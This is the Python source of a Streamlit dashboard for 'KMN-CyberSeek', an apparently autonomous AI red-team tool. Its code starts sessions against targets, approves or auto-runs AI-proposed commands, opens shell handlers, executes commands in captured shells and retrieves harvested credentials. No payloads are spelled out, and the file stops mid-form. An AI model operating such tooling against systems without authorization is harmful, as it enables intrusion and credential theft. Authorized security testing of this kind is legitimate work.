#!/usr/bin/env python3
"""
KMN-CyberSeek Streamlit Frontend
Web dashboard for AI-driven autonomous red team operations.
"""

# Version comes from the single source of truth (_version.py) so the sidebar,
# the API, and the README badge can never drift apart.
try:
    from _version import __version__ as APP_VERSION
except Exception:  # pragma: no cover - fallback if run from an odd cwd
    APP_VERSION = "0.0.0"

import html
import json
import logging
import os
import re
import time
from urllib.parse import quote, urlsplit
from datetime import datetime, timezone
from typing import Dict, List, Optional

import requests
import streamlit as st
from dotenv import dotenv_values
from streamlit_option_menu import option_menu

# Configure logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

# Backend API configuration — reads BACKEND_PORT from .env so changing the
# port in one place (.env or start.sh) is enough; no need to edit this file.
_backend_port = int(os.getenv("BACKEND_PORT", "6000"))
BACKEND_URL = f"http://localhost:{_backend_port}"
API_BASE = f"{BACKEND_URL}/api"


def _load_api_token() -> str:
    """Read the shared API_AUTH_TOKEN from .env (the backend generates and
    persists it there on first run). Re-read on every call since Streamlit
    re-executes this module on each rerun, so it self-heals once the backend
    has written the token."""
    env_path = os.path.join(os.getcwd(), ".env")
    if os.path.exists(env_path):
        token = dotenv_values(env_path).get("API_AUTH_TOKEN")
        if token:
            return token
    return os.getenv("API_AUTH_TOKEN", "")


class DashboardSession(requests.Session):
    """Browser-local principal override, including legacy dashboard requests."""

    def request(self, method, url, **kwargs):
        headers = dict(kwargs.pop("headers", {}) or {})
        headers = {k: v for k, v in headers.items() if k.lower() not in {"x-api-key", "authorization"}}
        entered_token = st.session_state.get("principal_token", "")
        if entered_token:
            headers["Authorization"] = "Bearer " + entered_token.strip()
        else:
            headers["X-API-Key"] = _load_api_token()
        kwargs["headers"] = headers
        kwargs.setdefault("timeout", 15)
        # This is a UI guard only. The server must independently enforce roles.
        if not ui_allows(method, urlsplit(url).path):
            response = requests.Response()
            response.status_code = 403
        else:
            try:
                response = super().request(method, url, **kwargs)
            except requests.RequestException:
                raise requests.RequestException("Backend request failed; check connectivity and access.") from None
        if response.status_code >= 400:
            # Never echo server bodies, request headers, or exception URLs into UI/logs.
            response._content = json.dumps({"detail": f"Backend request unavailable (HTTP {response.status_code}).",
                                            "message": f"Backend request unavailable (HTTP {response.status_code})."}).encode()
            response.encoding = "utf-8"
        return response


api_session = DashboardSession()


def can_operate():
    identity = st.session_state.get("dashboard_identity", {})
    role = identity.get("role", "")
    return role in {"admin", "operator"}


def can_review():
    return st.session_state.get("dashboard_identity", {}).get("role") in {"admin", "reviewer"}


def can_read_sensitive():
    identity = st.session_state.get("dashboard_identity", {})
    return identity.get("role") == "admin" or (
        identity.get("role") in {"operator", "reviewer"} and identity.get("sensitive_read") is True)


def ui_allows(method, path):
    """Mirror route capabilities, not session grants; the server enforces both."""
    method = method.upper()
    role = st.session_state.get("dashboard_identity", {}).get("role")
    if role == "admin":
        return True
    read = method in {"GET", "HEAD"}
    if read and path in {"/", "/health", "/api/identity", "/api/docs", "/api/redoc", "/openapi.json", "/api/openapi.json",
                         "/api/sessions", "/api/sessions/history", "/api/stats", "/api/vulnerabilities"}:
        return True
    if role not in {"viewer", "operator", "reviewer"}:
        return False
    match = re.fullmatch(r"/api/sessions/([^/]+)(?:/(.*))?", path)
    suffix = (match.group(2) or "") if match else None
    if match and match.group(1) != "history":
        if read:
            return suffix in {"", "report.json", "report.sarif", "vulnerabilities", "telemetry/summary", "completeness", "preflight"} or can_read_sensitive()
        if suffix.endswith("/verification") or suffix == "waivers" or (suffix == "assessment/coverage" and role == "reviewer"):
            return role == "reviewer"
        if role == "operator" and (
                suffix in {"full_auto", "complete", "cancel", "start", "analyze", "resume", "steer", "restart", "rescan"}
                or (can_read_sensitive() and suffix in {"assessment/import", "assessment/coverage", "sources/import", "handoffs"})
                or (can_read_sensitive() and suffix.startswith(("shells/", "pivot/")))):
            return True
        return suffix == "ask" and can_read_sensitive() and role in {"operator", "reviewer"}
    return (method == "POST" and role == "operator" and path in {"/api/start", "/api/preflight", "/api/execute"}) or (
        method == "POST" and role == "reviewer" and path == "/api/approve")


def dashboard_api(method, path, payload=None, params=None, raw=False):
    """Small offline-testable contract boundary; no sensitive error details."""
    try:
        response = api_session.request(method, f"{API_BASE}{path}", json=payload,
                                       params=params, timeout=60 if method.upper() == "POST" and path.endswith("/handoffs") else 30)
        if not 200 <= response.status_code < 300:
            return {"error": f"Unavailable (HTTP {response.status_code})."}
        return {"content": response.content} if raw else response.json()
    except Exception:
        return {"error": "Backend request failed; check connectivity and access."}


def session_path(session_id):
    return f"/sessions/{quote(str(session_id), safe='')}"


def render_checks(result):
    """A missing readiness contract must never become an implicit approval."""
    if not isinstance(result, dict) or result.get("error"):
        st.warning("Preflight unavailable. Session start is blocked.")
        return False
    checks = result.get("checks", [])
    if isinstance(checks, dict):
        checks = [{"name": name, **(value if isinstance(value, dict) else {"status": value})}
                  for name, value in checks.items()]
    if not isinstance(checks, list) or any(not isinstance(check, dict) for check in checks):
        st.warning("Preflight contract is incomplete. Session start is blocked.")
        return False
    for check in checks:
        status = check.get("status", "unknown")
        label = f"{check.get('name', check.get('id', 'Check'))}: {status}"
        if status in {"fail", "failed", "blocked"}:
            st.error(label)
        elif status in {"warn", "warning"}:
            st.warning(label)
        else:
            st.info(label)
    ready = result.get("ready") is True and bool(checks) and all(
        check.get("status") in {"ready", "pass", "passed", "warn", "warning"} for check in checks)
    if not ready:
        st.warning("Preflight is incomplete or failed. Session start is blocked.")
    return ready


def render_report_status(snapshot):
    summary = snapshot.get("summary", {})
    session = snapshot.get("session", {})
    completeness = snapshot.get("completeness", session.get("assessment_completeness", summary.get("completeness", {})))
    st.markdown("#### Server Report Status")
    st.write({"completeness": completeness.get("verdict", "unknown") if isinstance(completeness, dict) else "unknown",
              "objective_complete": summary.get("objective_complete", session.get("objective_complete", "unknown")),
              "closure": snapshot.get("closure", session.get("closure", session.get("status", "unknown")))})
    missing = completeness.get("missing_checks", []) if isinstance(completeness, dict) else []
    missing = snapshot.get("missing_checks", summary.get("missing_checks", missing))
    if missing:
        st.write({"missing_checks": [{k: check[k] for k in ("endpoint_id", "role", "category", "status") if k in check}
                                      for check in missing if isinstance(check, dict)]})
    if not isinstance(completeness, dict) or completeness.get("verdict") != "complete":
        st.warning("Partial/incomplete report: completeness is not confirmed by the server. Closure and objective completion do not imply full coverage.")
    if isinstance(completeness, dict) and completeness.get("blockers"):
        st.write({"blockers": [{k: check[k] for k in ("endpoint_id", "role", "category", "status", "reason") if k in check}
                               for check in completeness["blockers"] if isinstance(check, dict)]})


def show_safe_report(session_id):
    if st.button("Prepare Safe JSON Report", key=f"safe_report_{session_id}"):
        result = dashboard_api("GET", session_path(session_id) + "/report.json")
        key = f"safe_snapshot_{session_id}"
        st.session_state.pop(key, None)
        if result.get("error"):
            st.error(result["error"])
        else:
            st.session_state[key] = json.dumps(result, indent=2)
    data = st.session_state.get(f"safe_snapshot_{session_id}")
    if data:
        st.download_button("Download Safe JSON", data, file_name="safe-report.json",
                           mime="application/json", key=f"safe_download_{session_id}")


def sensitive_export_ack(session_id, scope="overview"):
    st.warning("Legacy exports may contain credentials, raw commands, AI decisions, and other sensitive data. Do not share them as safe reports.")
    acknowledged = st.checkbox("I acknowledge sensitive legacy exports", value=False,
                               key=f"legacy_ack_{scope}_{session_id}")
    if not acknowledged or not can_read_sensitive():
        prefixes = (("_report_md_", "_report_docx_", "_session_archive_") if scope == "overview"
                    else ("_export_json_", "_export_pdf_", "_export_html_"))
        for prefix in prefixes:
            st.session_state.pop(prefix + session_id, None)
    return acknowledged and can_read_sensitive()


def principal_changed():
    token = st.session_state.get("principal_token", "")
    st.session_state.clear()
    st.session_state["principal_token"] = token

# Session selectbox callback functions
def sync_sidebar():
    st.session_state.selected_session = st.session_state.sidebar_select

def sync_main():
    st.session_state.selected_session = st.session_state.main_select

# Page configuration
st.set_page_config(
    page_title="KMN-CyberSeek",
    page_icon="🛡️",
    layout="wide",
    initial_sidebar_state="expanded"
)

# Custom CSS
st.markdown("""
<style>
    .main-header {
        font-size: 2.5rem;
        color: #4CAF50;
        text-align: center;
        margin-bottom: 2rem;
    }
    .sub-header {
        font-size: 1.5rem;
        color: #2196F3;
        margin-top: 1.5rem;
        margin-bottom: 1rem;
    }
    .session-card {
        background-color: #262730;
        color: #f0f0f0 !important;
        padding: 1rem;
        border-radius: 0.5rem;
        margin-bottom: 1rem;
        border-left: 4px solid #4CAF50;
    }
    .command-card {
        background-color: #262730;
        color: #f0f0f0 !important;
        padding: 1rem;
        border-radius: 0.5rem;
        margin-bottom: 0.5rem;
        border-left: 4px solid #ff9800;
    }
    .high-risk {
        border-left: 4px solid #f44336 !important;
    }
    .medium-risk {
        border-left: 4px solid #ff9800 !important;
    }
    .low-risk {
        border-left: 4px solid #4CAF50 !important;
    }
    .terminal-output {
        background-color: #263238;
        color: #00ff00;
        font-family: 'Courier New', monospace;
        padding: 1rem;
        border-radius: 0.5rem;
        max-height: 400px;
        overflow-y: auto;
        white-space: pre-wrap;
        font-size: 0.9rem;
    }
    .status-badge {
        padding: 0.25rem 0.75rem;
        border-radius: 1rem;
        font-size: 0.8rem;
        font-weight: bold;
        display: inline-block;
        margin-left: 0.5rem;
    }
    .status-initialized { background-color: #2d3748; color: #e2e8f0 !important; }
    .status-scanning { background-color: #975a16; color: #fed7aa !important; }
    .status-analyzing { background-color: #22543d; color: #9ae6b4 !important; }
    .status-executing { background-color: #702459; color: #fbb6ce !important; }
    .status-ready { background-color: #4caf50; color: white; }
    .status-completed { background-color: #388e3c; color: white; }
    .status-failed { background-color: #d32f2f; color: white; }
    /* Ensure markdown text inside cards is readable */
    .session-card p, .session-card li, .session-card td, .session-card th,
    .command-card p, .command-card li, .command-card td, .command-card th {
        color: #f0f0f0 !important;
    }
    .session-card code, .command-card code {
        color: #f0f0f0 !important;
        background-color: rgba(255, 255, 255, 0.1);
    }
</style>
""", unsafe_allow_html=True)

# Session state initialization
if 'selected_session' not in st.session_state:
    st.session_state.selected_session = None
if 'ws_connected' not in st.session_state:
    st.session_state.ws_connected = False
if 'pending_commands' not in st.session_state:
    st.session_state.pending_commands = {}
if 'command_history' not in st.session_state:
    st.session_state.command_history = []
if 'force_nav_to_active' not in st.session_state:
    st.session_state.force_nav_to_active = False


def check_backend_health():
    """Check if backend is available."""
    try:
        response = api_session.get(f"{BACKEND_URL}/health", timeout=5)
        return response.status_code == 200
    except:
        return False


def get_sessions():
    """Get list of active sessions from backend."""
    try:
        response = api_session.get(f"{API_BASE}/sessions", timeout=5)
        if response.status_code == 200:
            return response.json().get("sessions", [])
    except Exception as e:
        logger.error(f"Failed to get sessions: {e}")
    return []


def start_session(target_ip: str, target_domain: str = "", session_name: str = "",
                 auto_approve: bool = False, max_auto_depth: int = 25,
                 authorization_confirmed: bool = False, full_auto: bool = False):
    """Start a new session. Returns the parsed response on success, or a dict
    with an "error" key (never raises) so callers can surface the real reason
    a session was rejected (e.g. invalid target, scope, missing authorization)."""
    try:
        payload = {
            "ip": target_ip,
            "domain": target_domain if target_domain else None,
            "session_name": session_name if session_name else None,
            "auto_approve": auto_approve,
            "max_auto_depth": max_auto_depth,
            "authorization_confirmed": authorization_confirmed,
            "full_auto": full_auto
        }
        response = api_session.post(f"{API_BASE}/start", json=payload, timeout=30)
        if response.status_code == 200:
            return response.json()
        try:
            detail = response.json().get("detail", response.text)
        except Exception:
            detail = response.text
        logger.error(f"Failed to start session: {response.status_code} {detail}")
        return {"error": detail}
    except Exception as e:
        logger.error(f"Failed to start session: {e}")
        return {"error": str(e)}


def get_session_details(session_id: str):
    """Get details of a specific session."""
    try:
        response = api_session.get(f"{API_BASE}/sessions/{session_id}", timeout=5)
        if response.status_code == 200:
            session_report = response.json()
            session_data = session_report.get("session", {})
            summary = session_report.get("summary", {})

            return {
                **session_data,
                "scan_results": session_report.get("scan_results", []),
                "discovered_hosts": session_report.get("discovered_hosts", []),
                "discovered_services": session_report.get("discovered_services", []),
                "commands_executed": session_report.get("commands_executed", []),
                "ai_decisions": session_report.get("ai_decisions", []),
                "evidence": session_report.get("evidence", []),
                "vulnerabilities": session_report.get("vulnerabilities", []),
                "credentials": session_report.get("credentials", []),
                "summary": summary,
                "completeness": session_report.get("completeness", session_data.get("assessment_completeness", {})),
                "discovered_hosts_count": summary.get("total_hosts", len(session_report.get("discovered_hosts", []))),
                "discovered_services_count": summary.get("total_services", len(session_report.get("discovered_services", []))),
                "commands_executed_count": summary.get("total_commands", len(session_report.get("commands_executed", []))),
                "ai_decisions_count": summary.get("ai_decisions_count", len(session_report.get("ai_decisions", []))),
            }
    except Exception as e:
        logger.error(f"Failed to get session details: {e}")
    return None


def set_session_full_auto(session_id: str, enabled: bool):
    """Toggle per-session Fully Autonomous mode on an existing session."""
    try:
        response = api_session.post(
            f"{API_BASE}/sessions/{session_id}/full_auto",
            json={"enabled": enabled}, timeout=10
        )
        return response.status_code == 200
    except Exception as e:
        logger.error(f"Failed to set full_auto for session {session_id}: {e}")
        return False


def get_pending_commands(session_id: str):
    """Get pending commands for a specific session."""
    try:
        response = api_session.get(f"{API_BASE}/sessions/{session_id}/pending_commands", timeout=5)
        if response.status_code == 200:
            return response.json().get("pending_commands", [])
    except Exception as e:
        logger.error(f"Failed to get pending commands: {e}")
    return []


def execute_command(session_id: str, command: str, auto_approve: bool = False):
    """Execute a command in a session."""
    try:
        payload = {
            "session_id": session_id,
            "command": command,
            "auto_approve": auto_approve
        }
        response = api_session.post(f"{API_BASE}/execute", json=payload, timeout=30)
        if response.status_code == 200:
            return response.json()
    except Exception as e:
        logger.error(f"Failed to execute command: {e}")
    return None


def approve_command(session_id: str, command_id: str):
    """Approve a pending command."""
    try:
        payload = {
            "session_id": session_id,
            "command_id": command_id,
            "approve": True
        }
        response = api_session.post(f"{API_BASE}/approve", json=payload, timeout=30)
        if response.status_code == 200:
            return response.json()
    except Exception as e:
        logger.error(f"Failed to approve command: {e}")
    return None


def deny_command(session_id: str, command_id: str):
    """Deny a pending command."""
    try:
        payload = {
            "session_id": session_id,
            "command_id": command_id,
            "approve": False
        }
        response = api_session.post(f"{API_BASE}/approve", json=payload, timeout=30)
        if response.status_code == 200:
            return response.json()
    except Exception as e:
        logger.error(f"Failed to deny command: {e}")
    return None


def resume_session(session_id: str):
    """Manually resume AI analysis for a session."""
    try:
        response = api_session.post(f"{API_BASE}/sessions/{session_id}/resume", timeout=30)
        if response.status_code == 200:
            return response.json()
    except Exception as e:
        logger.error(f"Failed to resume session: {e}")
    return None


def get_credentials_api(session_id: str):
    """Fetch captured credentials for a session from the backend."""
    try:
        response = api_session.get(f"{API_BASE}/sessions/{session_id}/credentials", timeout=5)
        if response.status_code == 200:
            return response.json().get("credentials", [])
    except Exception as e:
        logger.error(f"Failed to get credentials: {e}")
    return []


def start_threat_intel_research(topic: str):
    """Kick off AI-directed open-web research for a topic."""
    try:
        response = api_session.post(f"{API_BASE}/threat-intel/research", json={"topic": topic}, timeout=15)
        if response.status_code == 200:
            return response.json()
    except Exception as e:
        logger.error(f"Failed to start threat-intel research: {e}")
    return None


def get_threat_intel(topic: str = None):
    """Get cached threat-intel findings, optionally filtered by topic."""
    try:
        params = {"topic": topic} if topic else {}
        response = api_session.get(f"{API_BASE}/threat-intel", params=params, timeout=10)
        if response.status_code == 200:
            return response.json().get("findings", [])
    except Exception as e:
        logger.error(f"Failed to get threat intel: {e}")


def get_all_vulnerabilities(source_tool: str = None, service: str = None, risk_level: str = None):
    """Fetch structured vulnerability findings across all sessions from the DB."""
    try:
        params = {}
        if source_tool:
            params["source_tool"] = source_tool
        if service:
            params["service"] = service
        if risk_level:
            params["risk_level"] = risk_level
        response = api_session.get(f"{API_BASE}/vulnerabilities", params=params, timeout=10)
        if response.status_code == 200:
            return response.json().get("vulnerabilities", [])
    except Exception as e:
        logger.error(f"Failed to get global vulnerabilities: {e}")
    return []


# ── Shell session API helpers ─────────────────────────────────────────────────

def get_local_ip_suggestion() -> str:
    try:
        r = api_session.get(f"{API_BASE}/shells/local-ip", timeout=5)
        if r.status_code == 200:
            return r.json().get("local_ip", "")
    except Exception:
        pass
    return ""


def start_handler(session_id: str, lhost: str, lport: int, payload: str) -> Dict:
    try:
        r = api_session.post(
            f"{API_BASE}/sessions/{session_id}/shells/handler",
            json={"lhost": lhost, "lport": lport, "payload": payload},
            timeout=15,
        )
        if r.status_code == 200:
            return r.json()
    except Exception as e:
        logger.error(f"start_handler error: {e}")
    return {}


def stop_handler(session_id: str, handler_id: str) -> bool:
    try:
        r = api_session.delete(
            f"{API_BASE}/sessions/{session_id}/shells/handler/{handler_id}", timeout=10
        )
        return r.status_code == 200
    except Exception:
        return False


def get_handlers(session_id: str) -> list:
    try:
        r = api_session.get(f"{API_BASE}/sessions/{session_id}/shells/handlers", timeout=8)
        if r.status_code == 200:
            return r.json().get("handlers", [])
    except Exception:
        pass
    return []


def get_shell_sessions(session_id: str) -> list:
    try:
        r = api_session.get(f"{API_BASE}/sessions/{session_id}/shells", timeout=8)
        if r.status_code == 200:
            return r.json().get("sessions", [])
    except Exception:
        pass
    return []


def exec_shell_command(session_id: str, handler_id: str, msf_id: int, command: str) -> str:
    try:
        r = api_session.post(
            f"{API_BASE}/sessions/{session_id}/shells/{handler_id}/{msf_id}/exec",
            json={"command": command},
            timeout=30,
        )
        if r.status_code == 200:
            return r.json().get("output", "")
    except Exception as e:
        return f"[Error: {e}]"
    return "[Request failed]"


def get_shell_history(session_id: str, handler_id: str, msf_id: int) -> list:
    try:
        r = api_session.get(
            f"{API_BASE}/sessions/{session_id}/shells/{handler_id}/{msf_id}/history",
            timeout=8,
        )
        if r.status_code == 200:
            return r.json().get("history", [])
    except Exception:
        pass
    return []


def get_feature_flags_api() -> dict:
    """Current engine feature-flag values from the backend."""
    try:
        r = api_session.get(f"{API_BASE}/settings/features", timeout=6)
        if r.status_code == 200:
            return r.json().get("flags", {})
    except Exception:
        pass
    return {}


def set_feature_flags_api(**flags) -> dict:
    """Toggle engine feature flags (persisted to .env by the backend)."""
    try:
        r = api_session.post(f"{API_BASE}/settings/features", json=flags, timeout=10)
        if r.status_code == 200:
            return r.json()
        return {"status": "error", "message": f"HTTP {r.status_code}"}
    except Exception as e:
        return {"status": "error", "message": str(e)}


def get_bruteforce_status(session_id: str) -> list:
    """Decoupled brute-force worker job status for a session."""
    try:
        r = api_session.get(f"{API_BASE}/sessions/{session_id}/bruteforce", timeout=6)
        if r.status_code == 200:
            return r.json().get("jobs", [])
    except Exception:
        pass
    return []


def steer_session(session_id: str, instruction: str) -> dict:
    """Send a live natural-language steering instruction to the running AI."""
    try:
        r = api_session.post(
            f"{API_BASE}/sessions/{session_id}/steer",
            json={"instruction": instruction}, timeout=10,
        )
        if r.status_code == 200:
            return r.json()
        return {"status": "error", "message": f"HTTP {r.status_code}"}
    except Exception as e:
        return {"status": "error", "message": str(e)}


def ask_session(session_id: str, question: str) -> dict:
    """Ask the AI about the current engagement (read-only status chat)."""
    try:
        r = api_session.post(
            f"{API_BASE}/sessions/{session_id}/ask",
            json={"question": question}, timeout=60,
        )
        if r.status_code == 200:
            return r.json()
        return {"status": "error", "message": f"HTTP {r.status_code}"}
    except Exception as e:
        return {"status": "error", "message": str(e)}


def get_stats_api():
    try:
        r = api_session.get(f"{API_BASE}/stats", timeout=5)
        if r.status_code == 200:
            return r.json()
    except Exception as e:
        logger.error(f"get_stats_api: {e}")
    return None


def get_schedules_api():
    try:
        r = api_session.get(f"{API_BASE}/schedules", timeout=5)
        if r.status_code == 200:
            return r.json().get("schedules", [])
    except Exception as e:
        logger.error(f"get_schedules_api: {e}")
    return []


def create_schedule_api(payload: dict):
    try:
        r = api_session.post(f"{API_BASE}/schedules", json=payload, timeout=10)
        if r.status_code == 200:
            return r.json()
        return {"error": r.json().get("detail", r.text)}
    except Exception as e:
        return {"error": str(e)}


def update_schedule_status_api(scan_id: int, status: str):
    try:
        r = api_session.patch(f"{API_BASE}/schedules/{scan_id}", params={"status": status}, timeout=5)
        return r.status_code == 200
    except Exception as e:
        logger.error(f"update_schedule_status: {e}")
        return False


def get_session_history():
    """Get all sessions from DB (including completed/failed) via /api/sessions/history."""
    try:
        response = api_session.get(f"{API_BASE}/sessions/history", timeout=10)
        if response.status_code == 200:
            return response.json().get("sessions", [])
    except Exception as e:
        logger.error(f"Failed to get session history: {e}")
    return []


def cancel_session(session_id: str):
    """Hard-stop a session right now: cancels pending commands, stops owned
    shells/brute-force workers, and cancels the in-flight AI-loop task. Unlike
    a Steer instruction (a suggestion the AI may take several turns to act on,
    or ignore), this is immediate and does not depend on the AI's cooperation."""
    try:
        response = api_session.post(f"{API_BASE}/sessions/{session_id}/cancel", timeout=10)
        if response.status_code == 200:
            return response.json()
        try:
            detail = response.json().get("detail", response.text)
        except Exception:
            detail = response.text
        return {"status": "error", "message": detail}
    except Exception as e:
        logger.error(f"Failed to cancel session {session_id}: {e}")
        return {"status": "error", "message": str(e)}


def complete_session(session_id: str):
    """Mark a session as completed."""
    try:
        response = api_session.post(f"{API_BASE}/sessions/{session_id}/complete", timeout=10)
        if response.status_code == 200:
            return response.json()
        try:
            detail = response.json().get("detail", response.text)
        except Exception:
            detail = response.text
        return {"status": "error", "message": detail}
    except Exception as e:
        logger.error(f"Failed to complete session: {e}")
        return {"status": "error", "message": str(e)}


def main():
    """Main Streamlit application."""
    
    # Sidebar navigation
    with st.sidebar:
        st.markdown("## 🛡️ KMN-CyberSeek")
        st.caption(f"v{APP_VERSION} — AI-Driven Red Team Operator")
        st.markdown("---")

        st.text_input("Principal API token (this browser only)", type="password",
                      key="principal_token", on_change=principal_changed,
                      help="Blank uses the shared service-admin token in legacy mode only. An entered token uses Bearer authentication, with no admin fallback. Never written to a file.")
        identity = dashboard_api("GET", "/identity")
        st.session_state["dashboard_identity"] = identity if not identity.get("error") else {}
        st.caption("Role: " + str(st.session_state["dashboard_identity"].get("role", "unknown")))
        st.caption("Identity mode: " + str(st.session_state["dashboard_identity"].get("identity_mode", "unavailable")))
        st.caption("UI controls are advisory; authorization must be enforced by the server.")
        
        # Backend status
        backend_healthy = check_backend_health()
        status_color = "🟢" if backend_healthy else "🔴"
        status_text = "Connected" if backend_healthy else "Disconnected"
        st.markdown(f"### Backend Status: {status_color} {status_text}")

        if not backend_healthy:
            st.warning("Backend is not available. Please start the FastAPI server.")
            if st.button("🔄 Retry Connection"):
                st.rerun()

        # AI status — check .env directly (no extra API call needed)
        if backend_healthy:
            _ev = dotenv_values(".env")
            _provider   = _ev.get("AI_PROVIDER", "").strip()
            _key_names = {
                "deepseek": "DEEPSEEK_API_KEY", "api": "DEEPSEEK_API_KEY",
                "openai": "OPENAI_API_KEY", "anthropic": "ANTHROPIC_API_KEY",
                "openrouter": "OPENROUTER_API_KEY",
            }
            _api_key    = _ev.get(_key_names.get(_provider, ""), "").strip()
            _ollama_mdl = _ev.get("OLLAMA_MODEL", "").strip()
            _bad = ("your_deepseek", "your-api-key", "sk-xxx", "placeholder",
                    "example", "changeme", "insert_key")
            _api_ok   = (_provider in _key_names and _api_key and len(_api_key) > 10
                         and not any(p in _api_key.lower() for p in _bad))
            _local_ok = (_provider == "local" and bool(_ollama_mdl))
            _ai_ready = _api_ok or _local_ok
            ai_icon   = "🟢" if _ai_ready else "🟡"
            ai_label  = "AI Ready" if _ai_ready else "AI Not Configured"
            st.markdown(f"**AI Status:** {ai_icon} {ai_label}")
            if not _ai_ready:
                st.caption("⚙️ Settings → AI Configuration")
        
        # Navigation menu
        selected = option_menu(
            menu_title="Navigation",
            options=["Dashboard", "New Session", "Active Sessions", "Command Console",
                     "Threat Intel", "Schedules", "History", "Docs", "Settings"],
            icons=["speedometer2", "plus-circle", "list-task", "terminal",
                   "search", "calendar-check", "clock-history", "book", "gear"],
            menu_icon="cast",
            default_index=0,
            styles={
                "container": {"padding": "0!important"},
                "icon": {"color": "orange", "font-size": "20px"},
                "nav-link": {"font-size": "16px", "text-align": "left", "margin": "0px"},
                "nav-link-selected": {"background-color": "#4CAF50"},
            }
        )
        
        # Quick stats
        if backend_healthy:
            sessions = get_sessions()
            st.markdown("---")
            st.markdown("### 📊 Quick Stats")
            st.markdown(f"**Active Sessions:** {len(sessions)}")
            
            # Session selector
            if sessions:
                session_options = {s['session_id']: f"{s['target_ip']} ({s['status']})" for s in sessions}
                selected_session_id = st.selectbox(
                    "Select Session:",
                    options=list(session_options.keys()),
                    format_func=lambda x: session_options[x],
                    key="sidebar_select",
                    on_change=sync_sidebar
                )
                st.session_state.selected_session = selected_session_id
            else:
                st.info("No active sessions")
                st.session_state.selected_session = None
        
        st.markdown("---")
        st.markdown("### ℹ️ About")
        st.markdown(f"""
        KMN-CyberSeek is an AI-driven autonomous red team operator.

        **Features:**
        - AI-powered reconnaissance
        - Automated attack execution
        - Real-time monitoring
        - Manual approval workflow

        **Version:** {APP_VERSION}
        """)
    
    # Check if force navigation to active sessions is requested
    if st.session_state.force_nav_to_active:
        st.session_state.force_nav_to_active = False
        show_active_sessions()
    else:
        # Main content based on selected navigation
        if selected == "Dashboard":
            show_dashboard()
        elif selected == "New Session":
            show_new_session()
        elif selected == "Active Sessions":
            show_active_sessions()
        elif selected == "Command Console":
            if can_operate() and can_read_sensitive():
                show_command_console()
            else:
                st.info("Command Console requires an operator with sensitive-read permission.")
        elif selected == "Threat Intel":
            show_threat_intel()
        elif selected == "Schedules":
            show_schedules()
        elif selected == "History":
            show_history()
        elif selected == "Docs":
            show_docs()
        elif selected == "Settings":
            if st.session_state.get("dashboard_identity", {}).get("role") == "admin":
                show_settings()
            else:
                st.info("Settings require an administrator role.")


def show_dashboard():
    """Dashboard — live metrics + charts from /api/stats."""
    st.markdown("<h1 class='main-header'>📊 Dashboard</h1>", unsafe_allow_html=True)

    if not check_backend_health():
        st.error("Backend is not available. Please start the FastAPI server.")
        return

    stats = get_stats_api()
    sessions = get_sessions()  # active in-memory sessions

    # ── Top metrics row ────────────────────────────────────────────────────
    vuln = stats.get("vuln_distribution", {}) if stats else {}
    status_dist = stats.get("status_distribution", {}) if stats else {}

    total_sessions = sum(status_dist.values()) if status_dist else len(sessions)
    total_vulns = sum(vuln.values())
    scanning_now = len([s for s in sessions if s.get("status") == "scanning"])
    pending_cmds = len(st.session_state.get("pending_commands", []))

    m1, m2, m3, m4, m5, m6 = st.columns(6)
    m1.metric("Total Sessions", total_sessions)
    m2.metric("Active In-Memory", len(sessions))
    m3.metric("Scanning Now", scanning_now)
    m4.metric("Pending Approvals", pending_cmds)
    m5.metric("Total Vulns", total_vulns)
    m6.metric("Credentials Found", stats.get("credentials_total", 0) if stats else 0)

    st.divider()

    if not stats:
        st.warning("Could not load stats from backend.")
        return

    # ── Charts row 1: vuln distribution + status breakdown ────────────────
    c1, c2 = st.columns(2)

    with c1:
        st.markdown("#### Vulnerability Distribution")
        vuln_labels = ["High", "Medium", "Low", "Info"]
        vuln_values = [vuln.get("high", 0), vuln.get("medium", 0), vuln.get("low", 0), vuln.get("info", 0)]
        if any(vuln_values):
            import pandas as pd
            df_vuln = pd.DataFrame({"Risk": vuln_labels, "Count": vuln_values})
            st.bar_chart(df_vuln.set_index("Risk"))
        else:
            st.info("No vulnerability data yet.")

    with c2:
        st.markdown("#### Session Status Breakdown")
        if status_dist:
            import pandas as pd
            df_status = pd.DataFrame(
                {"Status": list(status_dist.keys()), "Count": list(status_dist.values())}
            )
            st.bar_chart(df_status.set_index("Status"))
        else:
            st.info("No session data yet.")

    # ── Charts row 2: sessions per day timeline ───────────────────────────
    st.markdown("#### Sessions Per Day (Last 14 Days)")
    spd = stats.get("sessions_per_day", [])
    if spd:
        import pandas as pd
        from datetime import datetime, timedelta

        # Fill in missing days so the timeline is continuous
        all_days = {
            (datetime.now(timezone.utc) - timedelta(days=i)).strftime("%Y-%m-%d"): 0
            for i in range(13, -1, -1)
        }
        for row in spd:
            all_days[row["day"]] = row["count"]
        df_spd = pd.DataFrame({"Date": list(all_days.keys()), "Sessions": list(all_days.values())})
        st.bar_chart(df_spd.set_index("Date"))
    else:
        st.info("No session timeline data yet.")

    # ── Top targets table ────────────────────────────────────────────────
    top_targets = stats.get("top_targets", [])
    if top_targets:
        st.markdown("#### Top Scanned Targets")
        import pandas as pd
        df_top = pd.DataFrame(top_targets)
        df_top.columns = ["Target", "Session Count"]
        st.dataframe(df_top, width="stretch", hide_index=True)

    # ── System status ────────────────────────────────────────────────────
    st.divider()
    st.markdown("#### System Status")
    components = {
        "API Server": ("Running", True),
        "Database": ("Connected", True),
        "AI Engine": ("Local (Ollama)", True),
        "Scanner": ("Ready", True),
    }
    sc1, sc2, sc3, sc4 = st.columns(4)
    for col, (name, (label, ok)) in zip([sc1, sc2, sc3, sc4], components.items()):
        icon = "🟢" if ok else "🔴"
        col.markdown(f"{icon} **{name}**  \n{label}")
    
def show_new_session():
    """New session creation page."""
    st.markdown("<h1 class='main-header'>🆕 New Session</h1>", unsafe_allow_html=True)
    
    if not check_backend_health():
        st.error("Backend is not available. Please start the FastAPI server.")
        return
    
    with st.form("new_session_form"):
        st.markdown("<h3 class='sub-header'>🎯 Target Information</h3>", unsafe_allow_html=True)
        
        col1, col2 = st.columns(2)
        
        with col1:
            target_ip = st.text_input(
                "Target IP / Domain / Subnet *",
                placeholder="192.168.1.1  or  example.com  or  192.168.1.0/24",
                help="Single IP, hostname, or CIDR subnet (e.g. 192.168.1.0/24). "
                     "For subnets, a ping sweep runs first to discover live hosts."
            )
        
        with col2:
            target_domain = st.text_input(
                "Domain Name (Optional)",
                placeholder="corp.internal",
                help="Optional domain name for the target"
            )
        
        st.markdown("<h3 class='sub-header'>⚙️ Session Configuration</h3>", unsafe_allow_html=True)
        
        col1, col2 = st.columns(2)
        
        with col1:
